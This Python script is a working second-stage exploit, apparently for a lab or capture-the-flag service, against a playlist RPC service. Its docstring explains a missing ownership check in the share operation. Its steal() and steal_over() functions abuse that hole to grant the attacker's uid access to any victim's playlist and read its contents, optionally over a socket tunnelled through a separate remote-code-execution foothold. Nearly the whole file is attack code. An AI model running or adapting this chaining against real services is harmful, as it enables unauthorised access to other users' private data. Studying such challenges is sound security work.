#!/usr/bin/env python3
"""v2 second stage (logic): read any playlist via the sharing path.

v2 adds SHARE_PLAYLIST, which grants `uid` view access to `playlist_id`.
The handler authenticates the caller but never checks that the caller *owns*
the playlist, and `uid` is taken verbatim from the request. An attacker can
therefore share any playlist (id enumerable via the global activity feed) with
their own uid and then view it through the normal (authz-checked) path.

Usage: RADIO_HOST=<front-ip> RADIO_PORT=8080 python3 v2_playlist_share.py <playlist_id>
"""
import os, socket, struct, sys, time
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    import front_inprocess as radio
except Exception:
    import radio

SID_PLAYLIST = 3
OP_VIEW, OP_SHARE = 3, 6


def _recvn(s, n, t=6):
    s.settimeout(t); b = b""
    while len(b) < n:
        c = s.recv(n - len(b))
        if not c:
            raise RuntimeError("closed")
        b += c
    return b


def _call(ip, port, secret, op, payload):
    s = socket.create_connection((ip, port), timeout=5)
    s.sendall(radio.rpc_frame(secret, SID_PLAYLIST, op, payload, rid=1))
    hdr = _recvn(s, 56)
    plen = struct.unpack("<I", hdr[12:16])[0]
    body = _recvn(s, plen) if plen else b""
    s.close()
    return body


def _call_over(sock, secret, op, payload):
    sock.sendall(radio.rpc_frame(secret, SID_PLAYLIST, op, payload, rid=1))
    hdr = _recvn(sock, 56)
    plen = struct.unpack("<I", hdr[12:16])[0]
    return _recvn(sock, plen) if plen else b""


def steal(playlist_host, playlist_port, secret, attacker_uid, attacker_token, victim_playlist):
    tok = (attacker_token.encode() if isinstance(attacker_token, str) else attacker_token)
    tok = tok.ljust(36, b"\x00")[:36]
    sh = _call(playlist_host, playlist_port, secret, OP_SHARE,
               struct.pack("<QQ36s", victim_playlist, attacker_uid, tok))
    assert sh[0] == 0, "SHARE failed"
    vp = _call(playlist_host, playlist_port, secret, OP_VIEW,
               struct.pack("<QQ36s", attacker_uid, victim_playlist, tok))
    assert vp[0] == 0, "VIEW failed"
    # ViewPlaylistResp: status(1) owner(8) title(64) description(512)
    return vp[1 + 8 + 64:1 + 8 + 64 + 512].split(b"\x00")[0]


def steal_over(sock, secret, attacker_uid, attacker_token, victim_playlist):
    """Same as steal() but over an already-connected socket (e.g. the Front
    RCE tunnel), so no direct reachability of the internal network is needed."""
    tok = (attacker_token.encode() if isinstance(attacker_token, str) else attacker_token)
    tok = tok.ljust(36, b"\x00")[:36]
    sh = _call_over(sock, secret, OP_SHARE,
                    struct.pack("<QQ36s", victim_playlist, attacker_uid, tok))
    assert sh[0] == 0, "SHARE failed"
    vp = _call_over(sock, secret, OP_VIEW,
                    struct.pack("<QQ36s", attacker_uid, victim_playlist, tok))
    assert vp[0] == 0, "VIEW failed"
    return vp[1 + 8 + 64:1 + 8 + 64 + 512].split(b"\x00")[0]


if __name__ == "__main__":
    print("Import and call steal(...) with a valid attacker session; "
          "or use the docker-aware driver in the repo tests.")
